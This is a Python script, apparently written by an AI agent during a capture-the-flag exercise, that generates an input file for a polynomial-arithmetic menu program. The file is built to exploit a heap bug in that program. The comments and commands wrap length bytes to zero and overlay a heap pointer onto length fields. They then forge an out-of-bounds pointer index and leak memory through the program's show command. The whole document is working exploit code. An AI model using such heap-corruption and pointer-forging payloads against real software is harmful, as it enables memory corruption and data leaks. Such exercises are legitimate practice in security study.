#!/usr/bin/env python3
from pathlib import Path

out = []

def add_poly(idx, deg, coeff):
    out.extend(["1", str(idx), str(deg)])
    for i in range(deg + 1):
        out.append(str(coeff if i == 0 else 0))

def mul(a, b):
    out.extend(["2", str(a), str(b)])

def add(a, b, c):
    out.extend(["3", str(a), str(b), str(c)])

def show(a):
    out.extend(["4", str(a)])

# Grow idx0 to length 0xf0. This lets us wrap selected valid length bytes to zero.
add_poly(0, 15, 1)
add_poly(2, 16, 1)
for _ in range(14):
    mul(2, 0)

# idx3/idx4 valid, but set their length bytes to zero so ptr128 initially reads NULL.
add_poly(3, 16, 0x1111)
add_poly(4, 16, 0x2222)
mul(0, 3)  # 0xf0 + 0x11 - 1 == 0 mod 256
mul(0, 4)

# Create ptr128 over len3/len4. This writes a heap pointer across len3/len4 while ptr3/ptr4 remain valid.
mul(2, 128)

# Copy low/high dwords of ptr128 (len3/len4) into ptr129's backing length slots (len5/len6).
add(3, 3, 5)
add(4, 4, 6)

# Use forged ptr129 as first operand and multiply into valid idx0, then show idx0.
mul(129, 0)
show(0)
out.append("5")

Path("/work/solve/attempt-codex-01/pointer_copy_probe.in").write_text("\n".join(out) + "\n")
